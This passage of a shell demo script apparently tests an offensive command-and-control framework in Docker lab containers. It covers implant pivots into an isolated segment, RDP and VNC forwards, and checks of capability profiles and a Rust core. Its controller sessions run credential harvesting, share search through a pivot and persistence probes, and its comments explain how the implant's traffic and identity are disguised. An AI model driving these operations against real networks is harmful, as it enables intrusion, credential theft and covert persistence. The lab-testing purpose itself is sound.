             "smbclient -L //127.0.0.1 -U ${SMB_USER}%'${SMB_PASS}' 2>/dev/null | grep -q share"; then
            ok=1; break
        fi
        sleep 1
    done
    SMB_TARGET_IP="$("$DOCKER" inspect fld-smb-target \
        --format "{{(index .NetworkSettings.Networks \"${NET_SEG}\").IPAddress}}" 2>/dev/null || true)"
    if [ -n "$ok" ]; then
        echo -e "  ${C_GREEN}\xE2\x9C\x93${C_RESET} fld-smb-target up at ${SMB_TARGET_IP} ${C_GRAY}(share=share, user=${SMB_USER})${C_RESET}"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} fld-smb-target slow to answer \xE2\x80\x94 check '${DOCKER} logs fld-smb-target'"
    fi

    # The pivot: on the mesh first (so it bootstraps and gets a peer id), then
    # ALSO connected to the segment. Attaching at `run` time is not possible for
    # two networks, so the second one is a `network connect`.
    echo -e "  ${C_GRAY}[smb] Starting the pivot (fld-a-smbpivot: mesh A + ${NET_SEG}, the only way in)...${C_RESET}"
    "$DOCKER" run -d --name fld-a-smbpivot --network "$NET_A" --restart unless-stopped \
        --platform "linux/${ARCH}" \
        "$img" --discovery dht --bootstrap "$boot" --relay --psk "$psk" --debug >/dev/null
    "$DOCKER" network connect "$NET_SEG" fld-a-smbpivot >/dev/null 2>&1 || true
    SMB_PIVOT_PEER=""
    for i in $(seq 1 30); do
        SMB_PIVOT_PEER="$("$DOCKER" logs fld-a-smbpivot 2>&1 | sed -n 's/.*Node started: \([0-9A-Za-z]*\).*/\1/p' | head -1 || true)"
        [ -n "$SMB_PIVOT_PEER" ] && break
        sleep 1
    done
    local pivseg
    pivseg="$("$DOCKER" inspect fld-a-smbpivot \
        --format "{{(index .NetworkSettings.Networks \"${NET_SEG}\").IPAddress}}" 2>/dev/null || true)"
    if [ -n "$SMB_PIVOT_PEER" ]; then
        echo -e "  ${C_GREEN}\xE2\x9C\x93${C_RESET} fld-a-smbpivot up ${C_GRAY}(segment leg ${pivseg:-?})${C_RESET} peer ${SMB_PIVOT_PEER}"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} fld-a-smbpivot peer ID not seen yet \xE2\x80\x94 check '${DOCKER} logs fld-a-smbpivot'"
    fi
}

# ── The RDP/VNC stage: a desktop in the segment, reached through the pivot ──
#
# WHAT IS ASSERTED, and why it is not a screenshot. A viewer renders into a
# canvas, so "it works" normally means somebody looked at a picture — which
# cannot be done unattended and cannot tell a live session from a black canvas
# with a broken decoder. cmd/deskprobe drives the SAME pkg/rdp the console
# viewer uses, plus a minimal RFB client, so this stage proves the transport and
# both protocols with no browser in the loop.
#
# The targets are given as a NAME, not an address, on purpose: an internal name
# is what an operator has, and it is the path that was broken until
# pkg/socks/exitdial.go — the exit resolved it through the implant's DoH
# resolver, which cannot answer an internal name, and the forward moved 0 bytes
# with no error anywhere.
desk_stage() {
    [ "$DESK_NODE" = "1" ] || return 0
    local pivot="${SMB_PIVOT_PEER:-}"
    if [ -z "$pivot" ]; then
        echo -e "  ${C_YELLOW}!${C_RESET} no segment pivot \xE2\x80\x94 RDP/VNC stage skipped"
        return 0
    fi

    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}\xF0\x9F\x96\xA5  RDP + VNC to a host with no implant on it${C_RESET}"
    echo -e "  ${C_GRAY}fld-desk-target sits only in ${NET_SEG}; the console has no interface there.${C_RESET}"

    # Isolation first: if the console could reach it, nothing below means anything.
    #
    # AND IT COULD NOT FAIL. This ran `bash -c` inside fld-a-op, which is
    # busybox and has no bash, so the exec failed for that reason and the ✓
    # below printed without the isolation ever being tested -- the premise of
    # this whole stage, self-confirming. nc is present in the operator image and
    # does test it: measured, it cannot reach the segment.
    if "$DOCKER" exec fld-a-op sh -c 'timeout 3 nc -z fld-desk-target 3389' >/dev/null 2>&1; then
        echo -e "  ${C_RED}\xE2\x9C\x97${C_RESET} the operator reached fld-desk-target directly \xE2\x80\x94 the segment is not isolated,"
        echo -e "    ${C_GRAY}so a successful session below would not prove the mesh carried it${C_RESET}"
        return 0
    fi
    echo -e "  ${C_GREEN}\xE2\x9C\x93${C_RESET} operator cannot open fld-desk-target:3389 ${C_GRAY}(no route \xE2\x80\x94 that is the point)${C_RESET}"

    # Re-runnable: forwards are keyed by local port and survive on the rascal, so
    # a stale one from an earlier run would be tested instead of a fresh one.
    "$DOCKER" exec -i -e MESH_PSK="$PSK_A" fld-a-op sh -c 'controller --audit "" 2>&1' >/dev/null 2>&1 <<EOF || true
sign -path /op.key
forward stop all
forward start fld-desk-target:3389 ${pivot} --port 13389
forward start fld-desk-target:5900 ${pivot} --port 15900
exit
EOF
    sleep 3

    local rdp_out vnc_out
    rdp_out="$("$DOCKER" exec fld-a-op sh -c "deskprobe rdp 127.0.0.1:13389 '${DESK_USER}' '${DESK_PASS}' 2>&1" || true)"
    if echo "$rdp_out" | pmatch '^OK rdp:'; then
        echo -e "  ${C_GREEN}\xE2\x9C\x93${C_RESET} RDP through the pivot: ${C_GRAY}$(echo "$rdp_out" | sed -n 's/^OK rdp: //p')${C_RESET}"
        echo -e "    ${C_GRAY}$(echo "$rdp_out" | sed -n 's/^  nla *//p' | head -1)${C_RESET}"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} RDP did not reach pixels: ${C_GRAY}$(echo "$rdp_out" | tail -1)${C_RESET}"
    fi

    vnc_out="$("$DOCKER" exec fld-a-op sh -c "deskprobe vnc 127.0.0.1:15900 2>&1" || true)"
    if echo "$vnc_out" | pmatch '^OK vnc:'; then
        echo -e "  ${C_GREEN}\xE2\x9C\x93${C_RESET} VNC through the pivot: ${C_GRAY}$(echo "$vnc_out" | sed -n 's/^OK vnc: //p')${C_RESET}"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} VNC did not reach a framebuffer: ${C_GRAY}$(echo "$vnc_out" | tail -1)${C_RESET}"
    fi

    echo -e "  ${C_GRAY}Interactive, in the console at :${PORT_A} \xE2\x80\x94 the two paths are NOT symmetric:${C_RESET}"
    echo -e "    ${C_CYAN}/rdpview?addr=fld-desk-target:3389&user=${DESK_USER}&peer=${pivot}${C_RESET}"
    echo -e "      ${C_GRAY}the RDP viewer opens the forward itself and stops it when the tab closes${C_RESET}"
    echo -e "    ${C_CYAN}/ws/vnc?mode=bind&host=127.0.0.1&port=15900${C_RESET}"
    echo -e "      ${C_GRAY}the VNC viewer takes no peer= \xE2\x80\x94 the forward above is already open for it${C_RESET}"
}

# The SMB card's \xE2\x9A\xA1 Prefill presets, as the controller env var that powers them.
# Only the PEER path is offered: the console has no interface on the segment, so a
# __controller__ preset would be an entry that cannot possibly work.
smb_prefills_json() {
    [ "$SMB" = "1" ] && [ -n "${SMB_PIVOT_PEER:-}" ] && [ -n "${SMB_TARGET_IP:-}" ] || { printf ''; return; }
    local esc="${SMB_PASS//\"/\\\"}"
    printf '[{"label":"fld-a-smbpivot \xE2\x86\x92 %s (segment)","node":"%s","host":"%s","user":"%s","secret":"%s","scope":"%s","autoconnect":true}]' \
        "$SMB_TARGET_IP" "$SMB_PIVOT_PEER" "$SMB_TARGET_IP" "$SMB_USER" "$esc" "$SMB_TARGET_IP"
}

# ── seed + sign-in the operator controller graph UI inside the anchor ──
seed_engagement() {
    local c="$1" label="$2" psk="$3"
    [ -n "$SEED_ENGAGEMENT" ] || return 0
    if "$DOCKER" exec -e MESH_PSK="$psk" "$c" sh -c \
        'test -s /usr/local/bin/seeddemo && seeddemo -engagement "'"$SEED_ENGAGEMENT"'" >/tmp/seed.log 2>&1'; then
        echo -e "  ${C_GREEN}✓${C_RESET} ${label} store seeded with engagement ${C_CYAN}${SEED_ENGAGEMENT}${C_RESET}"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} ${label} engagement seed failed; check '${DOCKER} exec ${c} cat /tmp/seed.log'"
    fi
}

# start_operator_graph <container> <priv> <host-port> <label> <psk>
start_operator_graph() {
    local c="$1" priv="$2" port="$3" label="$4" psk="$5"
    # Optional 6th arg: the SMB card's prefill presets. It rides as a CONTAINER
    # env var, never on the controller's argv, so the lab secret in it stays out
    # of `docker inspect`'s command line and out of any process listing.
    local prefills="${6:-}"
    echo -e "  ${C_GRAY}[graph] Launching ${label}'s controller graph UI + sign-in inside ${c}...${C_RESET}"
    printf '%s' "$priv" | "$DOCKER" exec -i "$c" sh -c 'umask 077; cat > /op.key'
    seed_engagement "$c" "$label" "$psk"
    local engflag=""
    [ -n "$SEED_ENGAGEMENT" ] && engflag="-engagement $SEED_ENGAGEMENT"
    # Auto-sign-in: feed `sign -path /op.key` on a retry schedule (idempotent — a
    # second sign is a harmless no-op) so a slow REPL/IPC start can't leave the
    # operator unauthenticated. `sleep infinity` keeps stdin (and the REPL) alive.
    if [ -n "$prefills" ]; then
        "$DOCKER" exec -d -e MESH_PSK="$psk" -e "RD_SMB_PREFILLS=${prefills}" "$c" sh -c \
            '{ for d in 3 3 4 5 8; do sleep "$d"; echo "sign -path /op.key"; done; sleep infinity; } | controller --graph '"$engflag"' --audit /tmp/audit.jsonl > /tmp/controller.log 2>&1'
    else
        "$DOCKER" exec -d -e MESH_PSK="$psk" "$c" sh -c \
            '{ for d in 3 3 4 5 8; do sleep "$d"; echo "sign -path /op.key"; done; sleep infinity; } | controller --graph '"$engflag"' --audit /tmp/audit.jsonl > /tmp/controller.log 2>&1'
    fi

    local gport="" i
    for i in $(seq 1 60); do
        gport="$("$DOCKER" exec "$c" sh -c 'cat /tmp/controller.log 2>/dev/null' \
            | sed 's/\x1b\[[0-9;]*m//g' | grep -oE '127\.0\.0\.1:[0-9]+' | head -1 | cut -d: -f2 || true)"
        [ -n "$gport" ] && break
        sleep 1
    done
    if [ -z "$gport" ]; then
        echo -e "  ${C_RED}✗ ${label}'s controller graph UI did not report a port${C_RESET}"
        "$DOCKER" exec "$c" sh -c 'cat /tmp/controller.log 2>/dev/null' | tail -8 || true
        return
    fi
    "$DOCKER" exec -d "$c" sh -c "socat TCP-LISTEN:${port},fork,reuseaddr TCP:127.0.0.1:${gport}"

    # Confirm against the AUTHORITATIVE browser view: /api/auth-status reflects the
    # rascal daemon's global sign-in state — exactly what the operator's browser sees
    # on load. Poll it (through the in-container bridge) rather than grepping the log.
    local signed="" j
    for j in $(seq 1 25); do
        if "$DOCKER" exec "$c" sh -c "wget -qO- http://127.0.0.1:${gport}/api/auth-status 2>/dev/null" | pmatch '"signed":true'; then
            signed="yes"; break
        fi
        sleep 1
    done
    if [ -n "$signed" ]; then
        echo -e "  ${C_GREEN}✓${C_RESET} ${label} graph UI bridged (host 127.0.0.1:${port} → ${c} :${gport}) — ${C_BOLD}auto-signed-in${C_RESET} ${C_GRAY}(open the URL, no sign-in prompt)${C_RESET}"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} ${label} graph UI bridged (host 127.0.0.1:${port} → ${c} :${gport}); sign-in not yet confirmed — check '${DOCKER} exec ${c} cat /tmp/controller.log'"
    fi
}


# ── Capability-profile smoke: drive the REAL mesh and assert the honest stub ──
# Runs a throwaway controller inside the operator anchor (same IPC socket as the
# graph UI), targets the minimal-capset victim over the mesh, and checks four
# things that can only be seen live:
#
#   1. `info` reports Profile/Caps for that peer,
#   2. a GATED command answers with the capability stub (prefix + --via hint),
#   3. a KEPT command (bof-list, minimal keeps `bof`) still works on it,
#   4. the SAME gated command works on a FULL peer, and
#   5. the minimal peer STILL FORWARDS `--via` traffic for that full peer — the
#      delegation doctrine the capability split depends on (the sensitive host
#      only forwards; the capability lives on a peer where it is plausible).
capset_smoke() {
    local c="$1" psk="$2" minpeer="$3" fullpeer="$4"
    [ "$MIN_NODE" = "1" ] || return 0
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}🎚  Capability profiles (live)${C_RESET}"
    if [ -z "$minpeer" ]; then
        echo -e "  ${C_YELLOW}!${C_RESET} no minimal-capset peer id — skipping the capability smoke"
        return 0
    fi

    # A throwaway TCP sink on relay 2 gives the --via leg something real to reach.
    # Addressed by IP on purpose: the rascal resolves names over DoH (stealth
    # default), which cannot resolve a Docker container name — a demo-environment
    # artefact, not a via bug.
    local sinkip
    # The mesh network BY NAME. A bare range over Networks has no separator, so a
    # container on two of them yields its addresses glued into one unusable
    # string -- which is what broke the VNC dial-back below.
    sinkip="$("$DOCKER" inspect fld-a-r2 \
        --format "{{(index .NetworkSettings.Networks \"${NET_A}\").IPAddress}}" 2>/dev/null || true)"
    if [ -n "$sinkip" ]; then
        "$DOCKER" exec -d fld-a-r2 sh -c 'socat TCP-LISTEN:445,fork,reuseaddr SYSTEM:"cat > /dev/null"' >/dev/null 2>&1 || true
        sleep 1
    fi

    local out
    out="$("$DOCKER" exec -i -e MESH_PSK="$psk" "$c" sh -c \
        'controller --audit "" 2>&1' <<EOF || true
sign -path /op.key
use ${minpeer}
info
harvest
bof-list
back
use ${fullpeer}
harvest env
netshare-search ${sinkip:-127.0.0.1} demo demo --via ${minpeer}
exit
EOF
)"
    # Leave no trace: the sink was ours.
    # `TCP-LISTEN[:]445`, NOT `TCP-LISTEN:445` -- AND THE BRACKET IS THE WHOLE
    # POINT. `pkill -f` matches full command lines, including the command line of
    # the shell running the pkill, which carries the pattern as a literal.
    # MEASURED in an alpine container, which is what these `docker exec`s run in:
    # with the plain spelling the shell killed ITSELF and the statement after the
    # pkill was never reached; with the bracket it was. GNU/BusyBox pkill does not
    # exclude its ancestors -- BSD pkill does, which is why this never showed on
    # the development host. Same fix as scripts/test/run-windows-tests.sh's
    # `http[.]server`, which this branch made the same day and did not carry here.
    [ -n "$sinkip" ] && "$DOCKER" exec fld-a-r2 sh -c 'pkill -f "TCP-LISTEN[:]445" || true' >/dev/null 2>&1 || true
    # Strip ANSI before matching: these checks assert CONTENT, not presentation. The
    # controller already suppresses colour when stdout is not a terminal (which it is not
    # here), but a transcript grep should not depend on that staying true.
    out="$(printf '%s' "$out" | sed 's/\x1b\[[0-9;]*m//g')"
    printf '%s' "$out" > /tmp/rd-capset-smoke.log

    local pass=0 fail=0
    _chk() { # <label> <grep-pattern>   (prefix the pattern with ! to assert ABSENCE)
        local pat="$2" want_absent=0
        case "$pat" in !*) pat="${pat#!}"; want_absent=1 ;; esac
        if [ "$want_absent" = 1 ]; then
            if printf '%s' "$out" | pmatch -i "$pat"; then
                echo -e "    ${C_RED}✗${C_RESET} $1 ${C_GRAY}(must NOT contain /$pat/)${C_RESET}"; fail=$((fail+1))
            else
                echo -e "    ${C_GREEN}✓${C_RESET} $1"; pass=$((pass+1))
            fi
            return
        fi
        if printf '%s' "$out" | pmatch "$pat"; then
            echo -e "    ${C_GREEN}✓${C_RESET} $1"; pass=$((pass+1))
        else
            echo -e "    ${C_RED}✗${C_RESET} $1 ${C_GRAY}(expected /$pat/)${C_RESET}"; fail=$((fail+1))
        fi
    }
    _chk "minimal peer reports its profile in info"        "Profile: *minimal"
    _chk "minimal peer reports its capability allowlist"   "Caps: *core,bof"
    _chk "gated command answers with the capability stub"  "capability-unavailable"
    _chk "stub names the missing capability (creds)"       "capability .creds."
    _chk "stub names the build it came from"               "profile=minimal build="
    _chk "stub points the operator at --via"               "\-\-via"
    _chk "stub is NOT an 'unknown command'"                "!unknown command"
    _chk "kept capability (bof) answers for real"          "BOF cache empty\|bytes  "
    # Accept BOTH response shapes: the controller renders a HARVEST card when the
    # result arrives synchronously, and prints the raw JSON when it comes back on
    # the async push path. Either proves the command really executed on the full
    # peer — asserting only on the rendered card made this check race-dependent.
    _chk "FULL peer runs the same command for real"         "HARVEST\\|\"findings\""
    # The delegation proof: the full peer's SMB dial went THROUGH the minimal peer
    # and reached the sink, so the failure is at the SMB layer — not "forward peer
    # could not reach" (via broken) and not a capability error (min peer refusing).
    _chk "minimal peer still forwards --via traffic"       "!forward peer could not reach"
    _chk "forwarded bytes reached the sink (SMB-layer fail)" "smb session setup\|session setup"
    # Exactly ONE stub in the whole transcript: harvest on the minimal peer. A
    # second one would mean info/bof-list, or the full peer, got gated by mistake.
    local nstub; nstub="$(printf '%s' "$out" | grep -c "capability-unavailable" || true)"
    if [ "$nstub" = "1" ]; then
        echo -e "    ${C_GREEN}✓${C_RESET} exactly one stubbed command in the transcript"; pass=$((pass+1))
    else
        echo -e "    ${C_RED}✗${C_RESET} expected exactly 1 stubbed command, saw ${nstub}"; fail=$((fail+1))
    fi

    if [ "$fail" -eq 0 ]; then
        echo -e "  ${C_GREEN}✓${C_RESET} capability profiles verified live ${C_GRAY}(${pass}/${pass} checks, log /tmp/rd-capset-smoke.log)${C_RESET}"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} ${fail} capability check(s) failed ${C_GRAY}— see /tmp/rd-capset-smoke.log${C_RESET}"
    fi
    echo -e "  ${C_GRAY}    minimal peer ${minpeer}  ·  full peer ${fullpeer}${C_RESET}"
    echo -e "  ${C_GRAY}    try it yourself: ${DOCKER} exec -it ${c} controller → use ${minpeer} → vmloot${C_RESET}"
}

# ── The Rust core, live on mesh A ──────────────────────────────────────────────
#
# THE GATE FOR MILESTONE 4, and it is console-level on purpose: every layer of
# the Rust core has its own test against a committed vector, and none of that
# answers "does an operator get an answer from it". This stage asks that.
#
# IT ASSERTS THE SAME STUB PROPERTIES AS capset_smoke, because the claim is that
# a Rust peer answers the way a Go minimal-profile peer does.
# scripts/rust_stage_contract_test.go reads both lists out of this file and
# fails when they diverge, so the two cannot drift apart.
#
# THREE THINGS THAT ARE DECISIONS, not incidental:
#
#  1. THE PEER IS DIALLED, not discovered. libp2p-mdns hardcodes its service
#     name (_p2p._udp.local), while Go derives _<12 hex>._udp.local. from the
#     PSK -- measured 2026-11-19 -- so there is no mDNS interop and a stage that
#     waited for discovery would report a peer that never joined. The Rust core
#     is started with --peer=<a Go node's multiaddr>.
#  2. THE KEY GOES IN THE ENVIRONMENT. The core takes no --psk flag, because an
#     argument vector is readable by every local user through ps or
#     /proc/<pid>/cmdline. `-e MESH_PSK=` is the only way in.
#  3. THE IDENTIFY STRING MUST NOT SAY "rust". A probe configured with
#     "internal/sync-mesh@v0.5.2-rust" joined perfectly and announced the word
#     to every peer on the mesh, which is the anomaly-by-contrast the field
#     exists to prevent.
rust_stage() {
    local c="$1" psk="$2" boot="$3" fullpeer="$4"
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}🦀 The Rust core, live on mesh A${C_RESET}"

    local crate="${ROOT:-.}/core-rs"
    local triple="aarch64-unknown-linux-musl"
    [ "$ARCH" = "amd64" ] && triple="x86_64-unknown-linux-musl"
    local artifact="${crate}/target/${triple}/release/core-rs"

    # An honest skip, with the command. "0 failed" from a stage that did nothing
    # is the most expensive kind of green.
    if [ ! -x "$artifact" ]; then
        local cargo="cargo"
        command -v cargo >/dev/null 2>&1 || cargo="$HOME/.cargo/bin/cargo"
        if [ ! -x "$cargo" ] && ! command -v cargo >/dev/null 2>&1; then
            echo -e "  ${C_YELLOW}!${C_RESET} skipping: no Rust toolchain on this host"
            echo -e "  ${C_GRAY}    install rustup, then: cd core-rs && cargo build --release --target ${triple}${C_RESET}"
            return 0
        fi
        # A COLD CARGO BUILD IS TEN TO TWENTY MINUTES OF SILENCE, in a script
        # whose other stages take seconds, and this one runs unattended (review
        # F-M6). MEASURED on Hackepeter-2.local: 384 locked packages, and the
        # release build of this crate takes ~11 minutes cold. An operator who
        # is not told that kills the demo thinking it hung.
        local pkgs="unknown"
        [ -f "${crate}/Cargo.lock" ] && pkgs="$(grep -c '^name = ' "${crate}/Cargo.lock" 2>/dev/null || echo unknown)"
        if [ -d "${crate}/target/${triple}/release" ]; then
            echo -e "  ${C_GRAY}    building the core for ${triple}… (incremental; the target directory exists)${C_RESET}"
        else
            echo -e "  ${C_YELLOW}!${C_RESET} ${C_BOLD}a COLD Rust build is about to start${C_RESET}" \
                "${C_GRAY}(${pkgs} locked packages, 10-20 minutes on this machine, no output" \
                "until it finishes — log /tmp/rd-rust-build.log). It is not hung.${C_RESET}"
            echo -e "  ${C_GRAY}    to skip it next time, build once by hand:" \
                "cd core-rs && cargo build --release --target ${triple}${C_RESET}"
        fi
        # From INSIDE the crate: cargo reads .cargo/config.toml from the working
        # directory, not from --manifest-path, and that file is what points the
        # link step at rust-lld. Measured both ways; the failure is a wall of
        # linker options that names no cause.
        if ! ( cd "$crate" && "$cargo" build --release --target "$triple" >/tmp/rd-rust-build.log 2>&1 ); then
            echo -e "  ${C_YELLOW}!${C_RESET} skipping: the core did not build ${C_GRAY}(see /tmp/rd-rust-build.log)${C_RESET}"
            echo -e "  ${C_GRAY}    reproduce: cd core-rs && cargo build --release --target ${triple}${C_RESET}"
            return 0
        fi
    fi
    local size; size="$(wc -c < "$artifact" | tr -d ' ')"
    echo -e "  ${C_GRAY}    core: ${triple}, $((size/1048576)) MiB${C_RESET}"

    # Configure it the way an operator would: kitgen appends the blob, including
    # the operator PUBLIC key the core verifies commands against. Without it the
    # core refuses to start at all, which is the point of for_startup.
    # UNDER THE REPO, not in $TMPDIR. On macOS `mktemp -d` returns a path under
    # /var/folders, which Docker Desktop does not share — the bind mount then
    # silently becomes a DIRECTORY inside the container and `docker run` fails
    # with "exec: /core: is a directory". Measured; the first version of this
    # stage reported "no peer id" because of it.
    local work="${DEMO_DIR}/rust-stage"
    rm -rf "$work"; mkdir -p "$work"
    cp "$artifact" "${work}/core-plain"
    printf '%s' "$OPA_PUB" > "${work}/op.pub"
    # `go run ./kitgen` on the HOST, the way ovl-identity already does it: no
    # built artifact to locate and no second copy of the path to keep in step.
    #
    # `--profile minimal` HERE AND `sleeper` IN THE BUILD ENGINE, and the
    # difference is deliberate rather than drift. This stage is a GATE CHECK: it
    # asks whether a Rust core built from the tree can be stamped, dialled and
    # identified, so it wants the smallest profile that still starts. The engine
    # stamps `sleeper` because that is what an operator's artefact gets. Measured
    # 2026-11-28 and again 2026-11-30: both profiles reach the mesh and complete
    # identify, so neither is load-bearing for this check. Ledgered as a minor on
    # 2026-11-27; named here instead of changed, because this script is the one
    # thing on this branch an operator runs unattended.
    if ! ( cd "$ROOT" && go run ./kitgen corecfg append \
            --in "${work}/core-plain" --out "${work}/core" --key "${work}/op.pub" \
            --profile minimal --caps core --build-id "rustgate0001" \
            --identify "internal/sync-mesh@v0.5.2-0.20261119080355-fd593a369a42" >/dev/null 2>&1 ); then
        echo -e "  ${C_YELLOW}!${C_RESET} skipping: kitgen corecfg append failed"
        rm -rf "$work"; return 0
    fi
    chmod +x "${work}/core"

    # On the mesh, dialling a Go node. RD_DEBUG makes it print the peer id and
    # its listen addresses, which is how this stage learns who it is.
    "$DOCKER" rm -f fld-a-rust >/dev/null 2>&1 || true
    # --entrypoint, because the demo image's entrypoint IS the Go rascal: without
    # it `/core` becomes an ARGUMENT to the rascal and the container comes up as
    # a Go peer. Measured the hard way — the stage reported "no peer id" while a
    # perfectly healthy Go node sat in the logs.
    "$DOCKER" run -d --name fld-a-rust --platform "linux/${ARCH}" --network "$NET_A" \
        -e MESH_PSK="$psk" -e RD_DEBUG=1 \
        -v "${work}/core:/core:ro" --entrypoint /core \
        "$(IMAGE)" --peer="$boot" >/tmp/rd-rust-run.log 2>&1 || {
            echo -e "  ${C_YELLOW}!${C_RESET} docker could not start the core:"
            sed 's/^/        /' /tmp/rd-rust-run.log
            rm -rf "$work"; return 0
        }
    sleep 6

    local rustpeer
    rustpeer="$("$DOCKER" logs fld-a-rust 2>&1 | sed -n 's/^peer \([A-Za-z0-9]*\).*/\1/p' | head -1)"
    if [ -z "$rustpeer" ]; then
        echo -e "  ${C_YELLOW}!${C_RESET} the Rust core did not report a peer id"
        "$DOCKER" logs fld-a-rust 2>&1 | tail -5 | sed 's/^/        /'
        "$DOCKER" rm -f fld-a-rust >/dev/null 2>&1 || true
        rm -rf "$work"; return 0
    fi

    # A throwaway TCP sink on relay 2, so the --via leg has something real to
    # reach. Addressed by IP on purpose, exactly as capset_smoke does it: the
    # rascal resolves names over DoH and cannot resolve a Docker container name.
    local sinkip
    sinkip="$("$DOCKER" inspect fld-a-r2 \
        --format "{{(index .NetworkSettings.Networks \"${NET_A}\").IPAddress}}" 2>/dev/null || true)"
    if [ -n "$sinkip" ]; then
        "$DOCKER" exec -d fld-a-r2 sh -c 'socat TCP-LISTEN:445,fork,reuseaddr SYSTEM:"cat > /dev/null"' >/dev/null 2>&1 || true
        sleep 1
    else
        # NO SINK IS NOT A FAILED FORWARD. Without fld-a-r2's address the
        # command below falls back to 127.0.0.1, which the forwarding peer
        # cannot reach — so the "forwarded bytes reached the sink" check fails
        # and its label blames the RUST CORE for a container that is not there.
        # Said here, where the fact is known, rather than inferred later from a
        # check that cannot tell the two apart.
        echo -e "  ${C_YELLOW}!${C_RESET} fld-a-r2 has no address on ${NET_A}: the --via forward check" \
            "below cannot distinguish a core that did not forward from a sink that" \
            "was never there, and will be reported as inconclusive rather than failed."
    fi

    # ONE session, signed once. `peers` is read from this transcript rather than
    # probed separately, because a second session that forgot to sign reports a
    # missing peer and looks exactly like a peer that never joined.
    local out
    out="$("$DOCKER" exec -i -e MESH_PSK="$psk" "$c" sh -c \
        'controller --audit "" 2>&1' <<EOF || true
sign -path /op.key
peers
use ${rustpeer}
info
ps
persist probe
persist facts
bof-list
back
use ${fullpeer}
netshare-search ${sinkip:-127.0.0.1} demo demo --via ${rustpeer}
exit
EOF
)"
    # `TCP-LISTEN[:]445`, NOT `TCP-LISTEN:445` -- AND THE BRACKET IS THE WHOLE
    # POINT. `pkill -f` matches full command lines, including the command line of
    # the shell running the pkill, which carries the pattern as a literal.
    # MEASURED in an alpine container, which is what these `docker exec`s run in:
    # with the plain spelling the shell killed ITSELF and the statement after the
    # pkill was never reached; with the bracket it was. GNU/BusyBox pkill does not
    # exclude its ancestors -- BSD pkill does, which is why this never showed on
    # the development host. Same fix as scripts/test/run-windows-tests.sh's
    # `http[.]server`, which this branch made the same day and did not carry here.
    [ -n "$sinkip" ] && "$DOCKER" exec fld-a-r2 sh -c 'pkill -f "TCP-LISTEN[:]445" || true' >/dev/null 2>&1 || true
    out="$(printf '%s' "$out" | sed 's/\x1b\[[0-9;]*m//g')"
    printf '%s' "$out" > /tmp/rd-rust-stage.log

    local pass=0 fail=0
    _rchk() { # <label> <grep-pattern>   (prefix with ! to assert ABSENCE)
        local pat="$2" want_absent=0
        case "$pat" in !*) pat="${pat#!}"; want_absent=1 ;; esac
        if [ "$want_absent" = 1 ]; then
            if printf '%s' "$out" | grep -qi "$pat"; then
                echo -e "    ${C_RED}✗${C_RESET} $1 ${C_GRAY}(must NOT contain /$pat/)${C_RESET}"; fail=$((fail+1))
            else
                echo -e "    ${C_GREEN}✓${C_RESET} $1"; pass=$((pass+1))
            fi
            return
        fi
        if printf '%s' "$out" | grep -q "$pat"; then
            echo -e "    ${C_GREEN}✓${C_RESET} $1"; pass=$((pass+1))
        else
            echo -e "    ${C_RED}✗${C_RESET} $1 ${C_GRAY}(expected /$pat/)${C_RESET}"; fail=$((fail+1))
        fi
    }

    # THE PEER ID ALONE CANNOT FAIL, which is what this line asked for and why it
    # was the worst check in the stage: `controller`'s `use` prints
    # `Peer <id> not found` ON FAILURE (controller/repl.go:128) and the script
    # TYPES `use ${rustpeer}` at the top of the transcript, so the id is present
    # either way. An operator then saw a green tick above fourteen red crosses
    # and debugged the wrong layer — the precise failure two days of 2026-11-28/29
    # were spent on. Review F-I4.
    #
    # `Selected:` is what `use` prints on SUCCESS (repl.go:135), and the absence
    # of `not found` is the other half: one of the two could still pass by
    # accident, both together cannot.
    _rchk "the Rust peer is in alice's peer list"            "Selected:.*$rustpeer"
    _rchk "  and the console did not report it missing"      "!$rustpeer not found"

    # THE SAME SIX STUB PROPERTIES capset_smoke asserts of the Go peer.
    _rchk "Rust peer reports its profile in info"            "Profile: *minimal"
    _rchk "ps answers for real (the container's own pids)"   "PID\|/core"
    _rchk "gated command answers with the capability stub"   "capability-unavailable"
    _rchk "stub names the missing capability (bof)"          "capability .bof."
    _rchk "stub names the build it came from"                "profile=minimal build="
    _rchk "stub points the operator at --via"                "\-\-via"
    _rchk "stub is NOT an 'unknown command'"                 "!unknown command"

    # PERSIST IS THE LAST TIER A COMMAND, and the probe is the verb that proves
    # the whole family reached the dispatch: it names the platform the probe RAN
    # on, lists the catalogue, and marks each technique feasible or not. A reply
    # that came from the stand-in layer, or from a half-wired dispatch, would not
    # carry the platform line.
    _rchk "persist probe names the platform it ran on"      "persist probe (linux)"
    _rchk "persist probe lists the Linux catalogue"         "systemd-user\|crontab-user\|xdg-autostart"
    _rchk "persist probe marks feasibility and risk"        "risk: low\|risk: medium"
    _rchk "persist probe recommends a technique"            "Recommended:"
    # `facts` IS THE OTHER READ-ONLY VERB, and it proves a different half: the
    # probe answers from the catalogue, facts answers from the HOST. An unknown
    # verb is deliberately not driven here — the console answers that one itself
    # with its own help card and never reaches the peer, so it is pinned in the
    # crate's own tests instead.
    _rchk "persist facts reports the host's own platform"   "platform=linux"
    # THE DELEGATION PROOF, and both halves are needed. The absence check alone
    # passes when the command was never dispatched at all, which is how the
    # first version of this stage reported a working tunnel it had not used.
    _rchk "Rust peer forwards --via traffic"                 "!forward peer could not reach"
    # INCONCLUSIVE IS A THIRD ANSWER, as the warning above promises. Without a
    # sink there is nothing for the forwarded bytes to reach, so a red cross here
    # would name the Rust core for a missing container -- and the operator would
    # chase the wrong thing. Counted as neither a pass nor a failure, and said.
    if [ -n "$sinkip" ]; then
        _rchk "forwarded bytes reached the sink (SMB-layer fail)" "smb session setup\|session setup"
    else
        echo -e "    ${C_GRAY}~${C_RESET} forwarded bytes reached the sink ${C_GRAY}(inconclusive: no sink on ${NET_A})${C_RESET}"
    fi

    # ── THE CARRIED SURFACE, COMMAND BY COMMAND, AGAINST A GO PEER ───────────
    #
    # WHAT THE CHECKS ABOVE DO NOT ANSWER. They drive six commands and assert
    # the capability stub. The claim this milestone makes is bigger: that every
